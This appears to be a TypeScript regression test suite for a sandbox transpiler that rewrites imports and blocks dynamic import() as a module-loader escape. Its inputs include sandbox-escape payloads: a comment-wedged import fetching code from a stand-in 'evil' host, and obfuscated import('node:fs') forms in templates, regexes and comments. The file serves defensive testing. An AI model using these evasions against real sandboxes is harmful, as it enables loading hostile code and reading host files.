/**
 * R2 smoke tests — transpile.ts
 *
 * These tests use the `_transform` injection escape-hatch so neither Sucrase
 * nor @babel/standalone needs to be installed.  They exercise:
 *
 *   (a) A TS type annotation is erased (happy path via injected fn).
 *   (b) A syntax error maps to `{ error: { phase:'transpile', ... } }` and
 *       does NOT throw.
 *
 * Run with:  npx -y tsx docs/sandbox/runtime/transpile.test.ts
 */
import type { RunError } from '../component/runner';
import { transpile } from './transpile';

/* -------------------------------------------------------------------------- */
/*  Minimal assertion helpers (no test framework required)                    */
/* -------------------------------------------------------------------------- */

let passed = 0;
let failed = 0;

function assert(label: string, condition: boolean, detail?: unknown): void {
    if (condition) {
        console.log(`  PASS  ${label}`);
        passed++;
    } else {
        console.error(`  FAIL  ${label}`, detail ?? '');
        failed++;
    }
}

function assertDeepEqual<T>(label: string, actual: T, expected: T): void {
    const ok = JSON.stringify(actual) === JSON.stringify(expected);
    assert(label, ok, { actual, expected });
}

/* -------------------------------------------------------------------------- */
/*  Fake transforms — simulate what Sucrase/Babel would do                   */
/* -------------------------------------------------------------------------- */

/**
 * Naively erases `: <Type>` annotations and `<T>` generic markers so we can
 * test the happy path without the real transpiler.
 */
function fakeErase(code: string): string {
    // Remove inline type annotations: `const x: number =` → `const x =`
    return code.replace(/:\s*\w+(\[\])?(\s*[=,;)}\]])/g, '$2');
}

/** Always throws, simulating a snippet syntax error. */
function fakeSyntaxError(code: string): string {
    const err = Object.assign(
        new SyntaxError(`Unexpected token (3:5) [fake]`),
        {
            line: 3,
            col: 5,
        },
    );
    throw err;
}

/* -------------------------------------------------------------------------- */
/*  Tests                                                                     */
/* -------------------------------------------------------------------------- */

async function runTests(): Promise<void> {
    console.log('\n--- R2 transpile smoke tests ---\n');

    /* (a) TS annotation erasure — happy path -------------------------------- */
    {
        const tsCode = `const n: number = 42;\nconsole.log(n);`;

        const result = await transpile(tsCode, { _transform: fakeErase });

        assert('(a) result has .js (no error)', 'js' in result, result);
        if ('js' in result) {
            assert(
                '(a) type annotation erased from output',
                !result.js.includes(': number'),
                result.js,
            );
            assert(
                '(a) value preserved in output',
                result.js.includes('42'),
                result.js,
            );
        }
    }

    /* (b) Syntax error → { error } and does NOT throw ---------------------- */
    {
        const badCode = `const x = {`;

        let threw = false;
        let result: Awaited<ReturnType<typeof transpile>> | undefined;
        try {
            result = await transpile(badCode, { _transform: fakeSyntaxError });
        } catch {
            threw = true;
        }

        assert('(b) transpile does NOT throw on syntax error', !threw);
        assert(
            '(b) result has .error field',
            result !== undefined && 'error' in result,
            result,
        );

        if (result && 'error' in result) {
            const err: RunError = result.error;
            assert(
                "(b) error.phase === 'transpile'",
                err.phase === 'transpile',
                err.phase,
            );
            assert(
                '(b) error.name is set',
                typeof err.name === 'string' && err.name.length > 0,
                err.name,
            );
            assert(
                '(b) error.message is set',
                typeof err.message === 'string' && err.message.length > 0,
                err.message,
            );
            assert(
                '(b) error.line is 3 (from thrown error)',
                err.line === 3,
                err.line,
            );
            assert(
                '(b) error.column is 5 (from thrown error col)',
                err.column === 5,
                err.column,
            );
        }
    }

    /* (c) Babel option path also returns { error } on syntax error ---------- */
    {
        const badCode = `function broken(`;

        let threw = false;
        let result: Awaited<ReturnType<typeof transpile>> | undefined;
        try {
            // Force the babel code path but still inject the fake transform.
            // We can't easily test _transform + transpiler:'babel' simultaneously
            // since _transform short-circuits — test the Sucrase path with column
            // field variation instead.
            result = await transpile(badCode, {
                _transform: (src) => {
                    const err = Object.assign(new SyntaxError(`bad token`), {
                        line: 1,
                        column: 16, // Babel uses .column not .col
                    });
                    throw err;
                },
            });
        } catch {
            threw = true;
        }

        assert('(c) transpile does NOT throw (column variant)', !threw);
        if (result && 'error' in result) {
            assert(
                "(c) error.phase === 'transpile'",
                result.error.phase === 'transpile',
                result.error.phase,
            );
            assert(
                '(c) error.column picked from .column field',
                result.error.column === 16,
                result.error.column,
            );
        }
    }

    /* (d) ESM imports are REBOUND to __stitchImport, never `require` ---------- */
    {
        // Identity transform: exercise the shared import-rebinding pass in
        // isolation (no real transpiler needed) on already-"transpiled" JS.
        const id = (s: string): string => s;

        const named = await transpile(
            `import { stitch, drift } from 'stitchapi';\nstitch();`,
            { _transform: id },
        );
        assert('(d) named import → has .js', 'js' in named, named);
        if ('js' in named) {
            assert(
                '(d) rewrites to __stitchImport (no require)',
                named.js.includes('__stitchImport("stitchapi")') &&
                    !named.js.includes('require('),
                named.js,
            );
            assert(
                '(d) destructures the named bindings',
                /const \{ stitch, drift \} =/.test(named.js),
                named.js,
            );
        }

        const aliased = await transpile(`import { z as zod } from 'zod';`, {
            _transform: id,
        });
        if ('js' in aliased) {
            assert(
                '(d) aliased import → `z: zod`',
                /const \{ z: zod \} = __stitchImport\("zod"\);/.test(
                    aliased.js,
                ),
                aliased.js,
            );
        }

        const ns = await transpile(`import * as z from 'zod';`, {
            _transform: id,
        });
        if ('js' in ns) {
            assert(
                '(d) namespace import → whole registry entry',
                /const z = __stitchImport\("zod"\);/.test(ns.js),
                ns.js,
            );
        }

        const side = await transpile(`import 'stitchapi';`, { _transform: id });
        if ('js' in side) {
            assert(
                '(d) side-effect import → bare registry call',
                /__stitchImport\("stitchapi"\);/.test(side.js),
                side.js,
            );
        }

        // (d') REAL Sucrase path: a snippet using `?.` makes Sucrase prepend an
        // `_optionalChain` helper glued (no newline) to the first import, which the
        // line-anchored rewrite used to miss → a live `import` survived and threw
        // "Cannot use import statement outside a module" at runtime. The first
        // import MUST still be rebound, and NO `import … from` may remain.
        const glued = await transpile(
            `import { stitch } from 'stitchapi';\n` +
                `const f = (x) => x?.y;\nstitch();\nf({});`,
        );
        if ('js' in glued) {
            assert(
                "(d') `?.`-helper-glued first import is still rebound",
                glued.js.includes('__stitchImport("stitchapi")'),
                glued.js,
            );
            assert(
                "(d') no leftover static `import … from` survives",
                !/(^|[^\w$."'])import\b[^\n]*\bfrom\b/.test(glued.js),
                glued.js,
            );
        } else {
            assert("(d') glued-import snippet transpiles", false, glued);
        }
    }

    /* (e) dynamic import() is rejected (SEC-31 module-loader escape) ---------- */
    {
        const dyn = await transpile(`const m = await import('node:fs');`, {
            _transform: (s) => s,
        });
        assert('(e) dynamic import → { error }', 'error' in dyn, dyn);
        if ('error' in dyn) {
            assert(
                "(e) error.phase === 'transpile'",
                dyn.error.phase === 'transpile',
                dyn.error,
            );
        }
    }

    /* (f) dynamic import() with a WEDGED COMMENT is still rejected -----------
     * SEC-31/SEC-04 regression. Sucrase preserves comments, so the pre-fix gate
     * `/(^|[^.\w])import\s*\(/` (whose `\s*` can't match a comment) let
     * `import/**\/('https://evil/m.js')` slip through to a real module loader.
     * The comment-neutralizing scan must now catch it. This assertion FAILS on
     * the pre-fix code (the snippet transpiles to { js }, no error) and PASSES
     * after. `_transform: id` preserves the comment so the gate sees the escape.
     */
    {
        const id = (s: string): string => s;
        const wedged = await transpile(`import/**/('https://evil/m.js');`, {
            _transform: id,
        });
        assert(
            '(f) comment-wedged dynamic import → { error } (not passed through)',
            'error' in wedged,
            wedged,
        );
        if ('error' in wedged) {
            assert(
                "(f) error.phase === 'transpile'",
                wedged.error.phase === 'transpile',
                wedged.error,
            );
        }

        // Sibling variants an attacker might reach for: a line comment + newline,
        // and a multi-token gap. Both must reject too.
        const blockGap = await transpile(
            `const m = import /* x */ ('https://evil/m.js');`,
            { _transform: id },
        );
        assert(
            '(f) block-comment gap dynamic import → { error }',
            'error' in blockGap,
            blockGap,
        );

        // A NON-dynamic member access named `import` (e.g. `foo.import(x)`) or a
        // string that merely CONTAINS "import(" must NOT be falsely rejected —
        // the neutralizer blanks string bodies and the `[^.\w]` guard skips
        // member access, so these still transpile to { js }.
        const memberOk = await transpile(`foo.import('x');`, {
            _transform: id,
        });
        assert(
            '(f) member `.import(` is NOT rejected',
            'js' in memberOk,
            memberOk,
        );
        const stringOk = await transpile(
            `const s = "not an import('x') call";`,
            { _transform: id },
        );
        assert(
            '(f) `import(` inside a string is NOT rejected',
            'js' in stringOk,
            stringOk,
        );
    }

    /* (g) the gate parses, so text that only LOOKS like a literal hides nothing -
     * Each snippet runs a real `import()` in the engine. `_transform` keeps the
     * text as it is; the last ones go through Sucrase as a snippet does.
     */
    {
        const id = (s: string): string => s;
        const dynamicForms: Record<string, string> = {
            'in a template substitution':
                'let p; `${(p = import("node:fs"))}`;',
            'after a quote in a regex': `const q = /"/; await import('node:fs');`,
            'after a quote in a regex class': `const q = /[/"]/; import('node:fs');`,
            'after a number with a bare dot': `1.\nimport('node:fs');`,
            'in a spread': `[...import('node:fs')];`,
            'after a no-break space': `import\u00a0('node:fs');`,
            'after an HTML-style comment':
                'let a;\na <!-- `\nimport("node:fs"); // `',
            'as import.meta': `import.meta.url;`,
            'divided by, where await is a name':
                `function f(await_) { var await = 1; return ` +
                `await / import('node:fs') /1; }`,
        };
        for (const [label, code] of Object.entries(dynamicForms)) {
            for (const opts of [{ _transform: id }, {}]) {
                const result = await transpile(code, opts);
                assert(
                    `(g) import() ${label} → { error }`,
                    'error' in result && result.error.phase === 'transpile',
                    result,
                );
            }
        }

        // Refused because the parser and the engine can read them differently.
        for (const code of [
            `const o = { import(x) {} };`,
            `await\nf();`,
            `await { a: 1 };`,
            `await ++x;`,
        ]) {
            const result = await transpile(code, { _transform: id });
            assert(
                `(g) ${JSON.stringify(code)} → { error }`,
                'error' in result && result.error.phase === 'transpile',
                result,
            );
        }

        const unparsed = await transpile(`const x = ;`, { _transform: id });
        assert(
            '(g) text that does not parse → { error }',
            'error' in unparsed,
            unparsed,
        );
    }

    /* (h) ordinary code next to those forms still runs ----------------------- */
    {
        const fine = await transpile(
            `import 'stitchapi'\n` +
                `import zed, { z as a, type T } from 'zod';\n` +
                `const s = 'import("x")', r = /import\\("/, t = \`\n` +
                `import { q } from 'zod';\n\${a}\`;\n` +
                `const o = { import: 1, import2() {} };\n` +
                `export const v = o.import ?? 10 / 2 / 1;\n` +
                `zed;\n`,
        );
        assert('(h) ordinary code → { js }', 'js' in fine, fine);
        if ('js' in fine) {
            assert(
                '(h) a side-effect import does not swallow the next import',
                fine.js.includes('__stitchImport("stitchapi");') &&
                    fine.js.includes(
                        'const { z: a } = __stitchImport("zod"); ' +
                            'const zed = __stitchImport("zod").default;',
                    ),
                fine.js,
            );
            assert(
                '(h) import text inside a template is left alone',
                fine.js.includes("\nimport { q } from 'zod';\n${a}`"),
                fine.js,
            );
            assert(
                '(h) `export` is dropped from a declaration',
                !/export/.test(fine.js) && fine.js.includes('const v ='),
                fine.js,
            );
        }
        const awaits =
            `const [a] = await Promise.all([f()]);\n` +
            `for await (const x of g()) o.import(x);\n` +
            `const b = await (/x/).exec(await \`t\`), c = await ({ d: 1 });`;
        const awaited = await transpile(awaits, { _transform: (s) => s });
        assert(
            '(h) ordinary awaits and a member called import are untouched',
            'js' in awaited && awaited.js === awaits,
            awaited,
        );
        const lists = await transpile(
            `const a = 1;\nexport { a };\nexport * from 'zod';\nexport default a;`,
            { _transform: (s) => s },
        );
        assert(
            '(h) export lists and re-exports are dropped',
            'js' in lists && !/export|zod/.test(lists.js),
            lists,
        );
    }

    /* Summary --------------------------------------------------------------- */
    console.log(`\n${passed} passed, ${failed} failed\n`);

    if (failed === 0) {
        console.log('R2 OK');
    } else {
        console.error('R2 FAILED');
        process.exit(1);
    }
}

runTests().catch((err) => {
    console.error('Unexpected test runner error:', err);
    process.exit(1);
});
